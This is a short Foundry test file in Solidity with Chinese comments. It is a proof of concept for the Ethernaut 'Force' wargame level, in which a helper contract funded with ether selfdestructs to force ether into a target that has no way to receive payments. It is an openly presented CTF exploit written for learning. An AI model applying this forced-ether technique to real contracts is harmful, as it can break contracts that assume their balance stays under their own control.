// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {Force} from "../src/Force.sol";
import {SendMoney} from "../src/SendMoney.sol";

// Ethernaut 第 7 关 Force 的 Foundry PoC：
// 目标一个收钱入口都没有，余额本应永远为 0；
// 帮手带钱部署后自毁，余额被强行转入目标——目标的代码根本没机会拒绝。
// 本地复现用户已在 Sepolia 上通关的打法。
contract ForcePoC is Test {
    Force force;

    function setUp() public {
        force = new Force();
    }

    function testSelfdestructForcesEtherIn() public {
        assertEq(address(force).balance, 0);
        SendMoney helper = new SendMoney{value: 0.001 ether}();
        helper.boom(address(force));
        assertEq(address(force).balance, 0.001 ether);
    }
}
